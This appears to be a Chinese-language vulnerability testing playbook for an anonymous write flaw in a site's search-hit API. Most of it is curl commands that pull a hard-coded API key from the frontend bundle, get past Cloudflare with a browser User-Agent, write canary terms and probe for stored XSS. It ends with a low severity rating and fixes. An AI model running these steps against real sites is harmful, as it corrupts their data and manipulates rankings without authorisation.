# /api/search-hit 匿名写入全局热门搜索词表（前端公开 key 即唯一门槛）

> 形态：SPA + FastAPI 风格 `/api/*`；全站唯一准入判据是从前端主包明文取到的 64 位 `X-API-Key`。
> 该 key 随构建轮换，**每次必须现取**，不要抄死值。

## 0. 前置条件

- 无需账号、无需会话、无需 `Authorization` / Telegram initData。
- 必须 IPv4 直连：`curl --noproxy '*' -4`（走平台/本机代理会 TLS 000/EOF 或改写响应，是最常见假阴性来源）。
- 必须带浏览器 UA，否则 Cloudflare 直接回 403 / 162B。
- 写入前先想好 canary 命名（建议 `zz<随机>`），并确认它能被肉眼从词表里认出。

## 1. 现取 X-API-Key

```bash
BASE=https://<target>
JS=$(curl -sS --noproxy '*' "$BASE/" | grep -oE '/simg/[^"]*web2\.app\.[0-9a-f]+\.js' | head -1)
curl -sS --noproxy '*' "$BASE$JS" -o app.js
K=$(grep -oE '[0-9a-f]{64}' app.js | head -1)
echo "$K"
# 交叉确认：app.js 里应以 API_KEY / X-API-Key 常量形式出现（不同构建变量名可能变化，但 64 位 hex 唯一）
```

## 2. 基线（先排除边缘层伪造 200，再谈漏洞）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# A) 已知可用只读端点，证明 key 与出口通道可用
curl -sS --noproxy '*' -4 -A "$UA" -H "X-API-Key: $K" \
     "$BASE/api/store-status" -w '\n[%{http_code} %{size_download}]\n'
# 期望 200 / ~96B {"success":true,"closed":false,...}

# B) 随机路径，排除边缘层对任意路径兜底 200
curl -sS --noproxy '*' -4 -A "$UA" -H "X-API-Key: $K" \
     "$BASE/api/zz-nope-<rand>" -w '\n[%{http_code} %{size_download}]\n'
# 期望 404 / 22B {"detail":"Not Found"}
```

## 3. 门形态（证明"有 key"不是"有身份"）

```bash
# 不带 key
curl -sS --noproxy '*' -4 -A "$UA" -X POST -H 'Content-Type: application/json' \
     -d '{"key":"zz_probe","name":"zz_probe"}' "$BASE/api/search-hit" \
     -w '\n[%{http_code} %{size_download}]\n'
# 期望 403 / 50B {"detail":"Access Denied. Invalid Authorization."}

# 带 key 但空体
curl ... -H "X-API-Key: $K" -d '{}' "$BASE/api/search-hit"
# 期望 200 / 12B {"ok":false}（进入业务层，说明门已过）

# 带 key + 真非管理员 Bearer（如有账号体系）
curl ... -H "X-API-Key: $K" -H "Authorization: Bearer <普通用户 token>" -d '{...}'
# 同样 200/11B {"ok":true} ⇒ Bearer 零增益，写侧不要求任何账号
```

## 4. 主判据：写入 + 回读

```bash
# 写入
curl -sS --noproxy '*' -4 -A "$UA" -X POST -H "X-API-Key: $K" \
     -H 'Content-Type: application/json' \
     -d '{"key":"zzcanary<rand>","name":"zzcanary<rand>"}' \
     "$BASE/api/search-hit" -w '\n[%{http_code} %{size_download}]\n'
# 期望 200 / 11B {"ok":true}

# 回读全站热词表（匿名可读）
curl -sS --noproxy '*' -4 -A "$UA" -H "X-API-Key: $K" "$BASE/api/search-popular"
# 期望 200 / ~1.3KB，形如 {"popular":{"VPN":288,"mlbb_global":45,...,"zzcanary<rand>":1}}
```

判定链（缺一步都不算成立）：

1. `ok:true` 只代表"受理"，**必须**在 `/api/search-popular` 回读到该 key；
2. 同 key 再发一次 → 200/11B，回读计数 `1 → 2` ⇒ **无幂等、无频控**；
3. 先记录词表总键数，写入后必须递增（如 87 → 88 → 89）；
4. 用不同 `key`/`name` 一对发一次 → 回读只出现 `key`、不出现 `name` ⇒ **落库键是 key，name 被丢弃**（决定可控污染字段）；
5. 发 `{"key":"zzcanary\"<b>q</b>","name":"n"}` → 回读 JSON 解析后的键名是字面 `zzcanary"<b>q</b>`（原始字节里的 `\"` 只是 JSON 序列化转义）⇒ **服务端零字符过滤**。

## 5. 方法面：无删除、无法自清

```bash
for M in GET POST PUT PATCH DELETE OPTIONS; do
  curl -sS --noproxy '*' -4 -A "$UA" -X $M -H "X-API-Key: $K" \
       "$BASE/api/search-hit" -D - -o /dev/null -w "$M %{http_code}\n"
done
# 期望：除 POST 外全部 405 / 31B {"detail":"Method Not Allowed"}，Allow: POST
```

⇒ 没有删除/清零接口，投入的 canary **会永久残留**在全局词表里。取证只用无害字符串（不带 script、不带外链），并在报告里如实写明残留数量与命名。

## 6. 影响范围与定级

- 可无限刷量、按次累加，直接操纵搜索下拉框的排序（数据完整性 / 排序操纵）。
- 可把任意字符串持久写入全站匿名可读数据集。
- **是否升级取决于读侧**：本例逐字节审计 live bundle，`SERVERPOP` 唯一消费点是 `pop(k){ ... return l + (SERVERPOP[k]||0); }` 作排序数值权重，**无任何 innerHTML/textContent 渲染路径**，键名不进 DOM → 存储型 XSS 链在读侧断掉，故定 low。
- 打同类目标时必须**重新审计读侧 bundle**，不能因为"能写 HTML 标签"就假设可 XSS。

## 7. 常见失败原因

- 不带浏览器 UA → CF 403/162B；走代理 → TLS 000/EOF 或被改写，看起来像"接口不存在"。
- 用了旧构建的 key → 403/50B `Access Denied. Invalid Authorization.`；每次都要从线上 bundle 现取。
- 只看到 `{"ok":true}` 就收工 → 无落库证据；必须以 `/api/search-popular` 的键与计数变化为准。
- 把 canary 放在 `name` 里 → 被服务端丢弃，回读不到，误判"没写进去"。
- 用 GET/PUT 探测该端点 → 405，不代表路由不存在（只有 POST 注册）。
- 单次写入就下结论"可无限刷量" → 必须再做一发同 key 重复提交并观察计数 +1。

## 8. 修复建议

- 不要把 API key 硬编码进前端 bundle（改用服务端会话、短期 token 或签名）；
- 写入侧加频控 + 幂等（按 key 合并/去重）+ 长度与字符白名单 + 每日配额；
- 提供删除/下架与审计接口，避免数据不可清理；
- 读侧渲染必须走 textContent 或严格转义（纵深防御）。